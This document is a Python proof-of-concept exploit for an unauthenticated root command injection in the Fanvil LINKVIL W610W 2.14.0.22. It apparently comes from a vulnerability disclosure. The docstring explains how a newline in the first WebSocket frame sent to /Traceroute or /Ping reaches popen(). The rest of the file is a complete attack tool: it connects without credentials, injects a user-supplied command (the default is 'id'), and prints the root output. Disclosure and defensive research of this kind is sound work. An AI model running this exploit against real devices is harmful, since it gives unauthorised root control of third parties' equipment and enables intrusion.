#!/usr/bin/env python3
"""Fanvil LINKVIL W610W 2.14.0.22 unauthenticated command injection.

The Rapid Logic HTTP server in /usr/sbin/XGUI completes a WebSocket
handshake on /Traceroute and /Ping without any authentication. The first
text frame is used as the target of "traceroute %s " / "ping %s " and is
executed through popen() (/bin/sh -c). The address validation accepts the
newline byte 0x0A, so everything after a newline is executed as a second
shell command by the root XGUI process.

Usage:
    python3 poc.py --host <host>
    python3 poc.py --host <host> --cmd "id"
    python3 poc.py --host <host> --path /Ping --cmd "id"

Default command is the non-destructive "id"; the expected output contains
"uid=0(root)".
"""
import argparse
import base64
import os
import socket
import struct
import sys
import time


def ws_connect(host, port, path, timeout=8):
    s = socket.create_connection((host, port), timeout=timeout)
    key = base64.b64encode(os.urandom(16)).decode()
    req = (
        "GET %s HTTP/1.1\r\n"
        "Host: %s:%d\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        "Sec-WebSocket-Key: %s\r\n"
        "Sec-WebSocket-Version: 13\r\n\r\n"
    ) % (path, host, port, key)
    s.sendall(req.encode())
    s.settimeout(4)
    buf = b""
    try:
        while b"\r\n\r\n" not in buf:
            data = s.recv(4096)
            if not data:
                break
            buf += data
    except socket.timeout:
        pass
    head, _, rest = buf.partition(b"\r\n\r\n")
    status = head.split(b"\r\n")[0] if head else b""
    if b"101" not in status:
        print("[-] WebSocket upgrade failed: %r" % status)
        sys.exit(1)
    print("[+] HTTP/1.1 101 Switching Protocols (no credentials sent)")
    return s, rest


def ws_send_text(s, text):
    payload = text.encode() if isinstance(text, str) else text
    mask = os.urandom(4)
    n = len(payload)
    hdr = bytearray([0x81])
    if n < 126:
        hdr.append(0x80 | n)
    elif n < 65536:
        hdr.append(0x80 | 126)
        hdr += struct.pack(">H", n)
    else:
        hdr.append(0x80 | 127)
        hdr += struct.pack(">Q", n)
    body = bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
    s.sendall(bytes(hdr) + mask + body)


def recv_exact(s, n, pre=b""):
    buf = pre
    while len(buf) < n:
        data = s.recv(n - len(buf))
        if not data:
            return None
        buf += data
    return buf


def ws_recv(s, pre, seconds=6):
    data = pre
    deadline = time.time() + seconds
    out = b""
    while time.time() < deadline:
        try:
            hdr = recv_exact(s, 2, data)
        except socket.timeout:
            continue
        if not hdr:
            break
        data = b""
        opcode = hdr[0] & 0x0F
        length = hdr[1] & 0x7F
        try:
            if length == 126:
                length = struct.unpack(">H", recv_exact(s, 2))[0]
            elif length == 127:
                length = struct.unpack(">Q", recv_exact(s, 8))[0]
            payload = recv_exact(s, length) if length else b""
        except socket.timeout:
            break
        if payload:
            out += payload
        if opcode == 0x8:
            break
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True)
    ap.add_argument("--port", type=int, default=80)
    ap.add_argument("--path", default="/Traceroute", choices=["/Traceroute", "/Ping"])
    ap.add_argument("--cmd", default="id")
    args = ap.parse_args()

    payload = "x\n" + args.cmd
    print("[*] %s:%d%s payload=%r" % (args.host, args.port, args.path, payload))
    s, rest = ws_connect(args.host, args.port, args.path)
    ws_send_text(s, payload)
    out = ws_recv(s, rest).decode(errors="replace")
    s.close()
    # The diagnostic output is NUL padded and may be followed by device logs.
    for line in out.split("\x00")[0].splitlines():
        print(line)
    if "uid=0(root)" in out:
        print("[+] command executed as root")
    else:
        print("[?] review the output above; execution depends on the device state")


if __name__ == "__main__":
    main()
